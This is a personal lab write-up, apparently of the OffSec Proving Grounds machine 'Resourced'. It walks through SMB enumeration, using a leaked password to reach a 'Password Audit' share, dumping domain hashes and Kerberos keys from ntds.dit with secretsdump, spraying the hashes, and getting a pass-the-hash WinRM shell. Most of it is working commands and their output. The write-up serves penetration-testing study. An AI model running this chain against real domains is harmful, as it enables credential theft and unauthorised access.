---
aliases: ["/ctf/archive/offsec---proving-grounds-writeups/windows/resourced/service-enumeration/139445-smb/", "/oscp/first-attempt/windows/resourced/service-enumeration/139445-smb/", "/blog/oscp/first-attempt/windows/resourced/service-enumeration/139445-smb/"]
---
# Environment Variables / Setup

```
export IP=192.168.230.175
```

# nmap 

```
nmap --script=smb-enum* -p 139,445 $IP
```

```
PORT    STATE SERVICE
139/tcp open  netbios-ssn
|_smb-enum-services: ERROR: Script execution failed (use -d to debug)
445/tcp open  microsoft-ds
|_smb-enum-services: ERROR: Script execution failed (use -d to debug)
```

# netexec 

Enumerate host
```
netexec smb $IP
```

```
SMB         192.168.230.175 445    RESOURCEDC       [*] Windows 10 / Server 2019 Build 17763 x64 (name:RESOURCEDC) (domain:resourced.local) (signing:True) (SMBv1:False)
```

# enum4linux-ng 

```
enum4linux-ng -A $IP
```

```
...
[*] Trying port 445/tcp
[+] Found policy:
Domain password information:
  Password history length: 24
  Minimum password length: 7
  Maximum password age: 41 days 23 hours 53 minutes
  Password properties:
  - DOMAIN_PASSWORD_COMPLEX: true
  - DOMAIN_PASSWORD_NO_ANON_CHANGE: false
  - DOMAIN_PASSWORD_NO_CLEAR_CHANGE: false
  - DOMAIN_PASSWORD_LOCKOUT_ADMINS: false
  - DOMAIN_PASSWORD_PASSWORD_STORE_CLEARTEXT: false
  - DOMAIN_PASSWORD_REFUSE_PASSWORD_CHANGE: false
Domain lockout information:
  Lockout observation window: 30 minutes
  Lockout duration: 30 minutes
  Lockout threshold: None
Domain logoff information:
  Force logoff time: not set
...
```

# smbclient

List shares as null user
```
smbclient -N -L \\$IP
```

Unsuccessful.

As Guest (without password)?

```
smbclient -U 'Guest' -L \\$IP
```

Also unsuccessful -- NT_STATUS_ACCOUNT_DISABLED, so we can't use it anywhere else like RDP either.

At this point, I realized that I totally overlooked credentials for v.ventz in [[135 MSRPC]]!
> Description :   New-hired, reminder: HotelCalifornia194!

(Added to findings in [[projects/oscp/first-attempt/Windows/Resourced/index|index]])
# Using V.Ventz credentials
Signing in as v.ventz:
`smbclient -U 'resourced.local/v.ventz' -L "//ResourceDC.resourced.local/"`

```
Sharename       Type      Comment
---------       ----      -------
ADMIN$          Disk      Remote Admin
C$              Disk      Default share
IPC$            IPC       Remote IPC
NETLOGON        Disk      Logon server share
Password Audit  Disk
SYSVOL          Disk      Logon server share
Reconnecting with SMB1 for workgroup listing.
do_connect: Connection to ResourceDC.resourced.local failed (Error NT_STATUS_RESOURCE_NAME_NOT_FOUND)
Unable to connect with SMB1 -- no workgroup available
```

Reconnect and browse shares:

`smbclient -U 'resourced.local/v.ventz' --password=HotelCalifornia194! '//ResourceDC.resourced.local/Password Audit'`

Password Audit sounds promising and contains two directories, 'Active Directory' and 'Registry'.

'Active Directory' has ntds.dit, which is the database file which holds all authentication information for an active directory domain. This is a great finding for us.

![[Pasted image 20250808100927.png]]

We also have the SECURITY and SYSTEM hives under the Registry Directory. I'll download these as well.
*When re-attempting to download SYSTEM on a subsequent solve, I encountered timeout issues, since it's a much larer file than SECURITY. I fixed this by setting a higher timeout like -t 600:*
![[Pasted image 20250811193436.png]]

To extract useful secrets from the database, we can use ntds.dit, SYSTEM, and SECURITY together back on our attacking system.

`impacket-secretsdump -ntds ntds.dit -system SYSTEM LOCAL`

```
[*] Target system bootKey: 0x6f961da31c7ffaf16683f78e04c3e03d
[*] Dumping Domain Credentials (domain\uid:rid:lmhash:nthash)
[*] Searching for pekList, be patient
[*] PEK # 0 found and decrypted: 9298735ba0d788c4fc05528650553f94
[*] Reading and decrypting hashes from ntds.dit
Administrator:500:aad3b435b51404eeaad3b435b51404ee:12579b1666d4ac10f0f59f300776495f:::
Guest:501:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
RESOURCEDC$:1000:aad3b435b51404eeaad3b435b51404ee:9ddb6f4d9d01fedeb4bccfb09df1b39d:::
krbtgt:502:aad3b435b51404eeaad3b435b51404ee:3004b16f88664fbebfcb9ed272b0565b:::
M.Mason:1103:aad3b435b51404eeaad3b435b51404ee:3105e0f6af52aba8e11d19f27e487e45:::
K.Keen:1104:aad3b435b51404eeaad3b435b51404ee:204410cc5a7147cd52a04ddae6754b0c:::
L.Livingstone:1105:aad3b435b51404eeaad3b435b51404ee:19a3a7550ce8c505c2d46b5e39d6f808:::
J.Johnson:1106:aad3b435b51404eeaad3b435b51404ee:3e028552b946cc4f282b72879f63b726:::
V.Ventz:1107:aad3b435b51404eeaad3b435b51404ee:913c144caea1c0a936fd1ccb46929d3c:::
S.Swanson:1108:aad3b435b51404eeaad3b435b51404ee:bd7c11a9021d2708eda561984f3c8939:::
P.Parker:1109:aad3b435b51404eeaad3b435b51404ee:980910b8fc2e4fe9d482123301dd19fe:::
R.Robinson:1110:aad3b435b51404eeaad3b435b51404ee:fea5a148c14cf51590456b2102b29fac:::
D.Durant:1111:aad3b435b51404eeaad3b435b51404ee:08aca8ed17a9eec9fac4acdcb4652c35:::
G.Goldberg:1112:aad3b435b51404eeaad3b435b51404ee:62e16d17c3015c47b4d513e65ca757a2:::
[*] Kerberos keys from ntds.dit
Administrator:aes256-cts-hmac-sha1-96:73410f03554a21fb0421376de7f01d5fe401b8735d4aa9d480ac1c1cdd9dc0c8
Administrator:aes128-cts-hmac-sha1-96:b4fc11e40a842fff6825e93952630ba2
Administrator:des-cbc-md5:80861f1a80f1232f
RESOURCEDC$:aes256-cts-hmac-sha1-96:b97344a63d83f985698a420055aa8ab4194e3bef27b17a8f79c25d18a308b2a4
RESOURCEDC$:aes128-cts-hmac-sha1-96:27ea2c704e75c6d786cf7e8ca90e0a6a
RESOURCEDC$:des-cbc-md5:ab089e317a161cc1
krbtgt:aes256-cts-hmac-sha1-96:12b5d40410eb374b6b839ba6b59382cfbe2f66bd2e238c18d4fb409f4a8ac7c5
krbtgt:aes128-cts-hmac-sha1-96:3165b2a56efb5730cfd34f2df472631a
krbtgt:des-cbc-md5:f1b602194f3713f8
M.Mason:aes256-cts-hmac-sha1-96:21e5d6f67736d60430facb0d2d93c8f1ab02da0a4d4fe95cf51554422606cb04
M.Mason:aes128-cts-hmac-sha1-96:99d5ca7207ce4c406c811194890785b9
M.Mason:des-cbc-md5:268501b50e0bf47c
K.Keen:aes256-cts-hmac-sha1-96:9a6230a64b4fe7ca8cfd29f46d1e4e3484240859cfacd7f67310b40b8c43eb6f
K.Keen:aes128-cts-hmac-sha1-96:e767891c7f02fdf7c1d938b7835b0115
K.Keen:des-cbc-md5:572cce13b38ce6da
L.Livingstone:aes256-cts-hmac-sha1-96:cd8a547ac158c0116575b0b5e88c10aac57b1a2d42e2ae330669a89417db9e8f
L.Livingstone:aes128-cts-hmac-sha1-96:1dec73e935e57e4f431ac9010d7ce6f6
L.Livingstone:des-cbc-md5:bf01fb23d0e6d0ab
J.Johnson:aes256-cts-hmac-sha1-96:0452f421573ac15a0f23ade5ca0d6eada06ae85f0b7eb27fe54596e887c41bd6
J.Johnson:aes128-cts-hmac-sha1-96:c438ef912271dbbfc83ea65d6f5fb087
J.Johnson:des-cbc-md5:ea01d3d69d7c57f4
V.Ventz:aes256-cts-hmac-sha1-96:4951bb2bfbb0ffad425d4de2353307aa680ae05d7b22c3574c221da2cfb6d28c
V.Ventz:aes128-cts-hmac-sha1-96:ea815fe7c1112385423668bb17d3f51d
V.Ventz:des-cbc-md5:4af77a3d1cf7c480
S.Swanson:aes256-cts-hmac-sha1-96:8a5d49e4bfdb26b6fb1186ccc80950d01d51e11d3c2cda1635a0d3321efb0085
S.Swanson:aes128-cts-hmac-sha1-96:6c5699aaa888eb4ec2bf1f4b1d25ec4a
S.Swanson:des-cbc-md5:5d37583eae1f2f34
P.Parker:aes256-cts-hmac-sha1-96:e548797e7c4249ff38f5498771f6914ae54cf54ec8c69366d353ca8aaddd97cb
P.Parker:aes128-cts-hmac-sha1-96:e71c552013df33c9e42deb6e375f6230
P.Parker:des-cbc-md5:083b37079dcd764f
R.Robinson:aes256-cts-hmac-sha1-96:90ad0b9283a3661176121b6bf2424f7e2894079edcc13121fa0292ec5d3ddb5b
R.Robinson:aes128-cts-hmac-sha1-96:2210ad6b5ae14ce898cebd7f004d0bef
R.Robinson:des-cbc-md5:7051d568dfd0852f
D.Durant:aes256-cts-hmac-sha1-96:a105c3d5cc97fdc0551ea49fdadc281b733b3033300f4b518f965d9e9857f27a
D.Durant:aes128-cts-hmac-sha1-96:8a2b701764d6fdab7ca599cb455baea3
D.Durant:des-cbc-md5:376119bfcea815f8
G.Goldberg:aes256-cts-hmac-sha1-96:0d6ac3733668c6c0a2b32a3d10561b2fe790dab2c9085a12cf74c7be5aad9a91
G.Goldberg:aes128-cts-hmac-sha1-96:00f4d3e907818ce4ebe3e790d3e59bf7
G.Goldberg:des-cbc-md5:3e20fd1a25687673
[*] Cleaning up...
```

Let's try accessing SMB as v.ventz again, this time using their hash:

`netexec smb ResourceDC.resourced.local -u 'v.ventz' -H '913c144caea1c0a936fd1ccb46929d3c' --shares`

```
SMB         192.168.215.175 445    RESOURCEDC       [*] Windows 10 / Server 2019 Build 17763 x64 (name:RESOURCEDC) (domain:resourced.local) (signing:True) (SMBv1:False)
SMB         192.168.215.175 445    RESOURCEDC       [+] resourced.local\v.ventz:913c144caea1c0a936fd1ccb46929d3c
SMB         192.168.215.175 445    RESOURCEDC       [*] Enumerated shares
SMB         192.168.215.175 445    RESOURCEDC       Share           Permissions     Remark
SMB         192.168.215.175 445    RESOURCEDC       -----           -----------     ------
SMB         192.168.215.175 445    RESOURCEDC       ADMIN$                          Remote Admin
...
```

![[Pasted image 20250811200148.png]]

Success!

Can we get in as admin?

`impacket-psexec RESOURCED.LOCAL/Administrator@$IP -hashes :12579b1666d4ac10f0f59f300776495f`

```
[-] SMB SessionError: code: 0xc000006d - STATUS_LOGON_FAILURE - The attempted logon is invalid. This is either due to a bad username or authentication information.
```

Unusual for Administrator to not have remote access. Lets enumerate all.
Make secretsdump.txt from output by removing everything except for NTLM hash entries:
```
Administrator:500:aad3b435b51404eeaad3b435b51404ee:12579b1666d4ac10f0f59f300776495f:::
Guest:501:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
RESOURCEDC$:1000:aad3b435b51404eeaad3b435b51404ee:9ddb6f4d9d01fedeb4bccfb09df1b39d:::
krbtgt:502:aad3b435b51404eeaad3b435b51404ee:3004b16f88664fbebfcb9ed272b0565b:::
M.Mason:1103:aad3b435b51404eeaad3b435b51404ee:3105e0f6af52aba8e11d19f27e487e45:::
K.Keen:1104:aad3b435b51404eeaad3b435b51404ee:204410cc5a7147cd52a04ddae6754b0c:::
L.Livingstone:1105:aad3b435b51404eeaad3b435b51404ee:19a3a7550ce8c505c2d46b5e39d6f808:::
J.Johnson:1106:aad3b435b51404eeaad3b435b51404ee:3e028552b946cc4f282b72879f63b726:::
V.Ventz:1107:aad3b435b51404eeaad3b435b51404ee:913c144caea1c0a936fd1ccb46929d3c:::
S.Swanson:1108:aad3b435b51404eeaad3b435b51404ee:bd7c11a9021d2708eda561984f3c8939:::
P.Parker:1109:aad3b435b51404eeaad3b435b51404ee:980910b8fc2e4fe9d482123301dd19fe:::
R.Robinson:1110:aad3b435b51404eeaad3b435b51404ee:fea5a148c14cf51590456b2102b29fac:::
D.Durant:1111:aad3b435b51404eeaad3b435b51404ee:08aca8ed17a9eec9fac4acdcb4652c35:::
G.Goldberg:1112:aad3b435b51404eeaad3b435b51404ee:62e16d17c3015c47b4d513e65ca757a2:::
```


Then create separate user and hashe files:
`awk -F: '/^[^#]/ {print $1 > "users.txt"; print $4 > "hashes.txt"}' secretsdump.txt`

Finally, spray to see which credential gives accesss:
`netexec smb 192.168.215.175 -u users.txt -H hashes.txt --continue-on-success`

We get L.Livingstone with 19a3a7550ce8c505c2d46b5e39d6f808:

![[Pasted image 20250811204105.png]]

We also see V.Ventz with 913c144caea1c0a936fd1ccb46929d3c as confirmed earlier:

![[Pasted image 20250811204138.png]]

Can we get a shell with either of these?

Not for V.Ventz:

`evil-winrm -i ResourceDC.resourced.local -u 'V.Ventz' -H '913c144caea1c0a936fd1ccb46929d3c'`

![[Pasted image 20250811205035.png]]

Yes for L.Livingstone!!!

`evil-winrm -i ResourceDC.resourced.local -u 'L.Livingstone' -H '19a3a7550ce8c505c2d46b5e39d6f808'`

![[Pasted image 20250811205200.png]]

# Continue: [[Local Privilege Escalation|privilege escalation]].

# References
- https://0xdf.gitlab.io/cheatsheets/smb-enum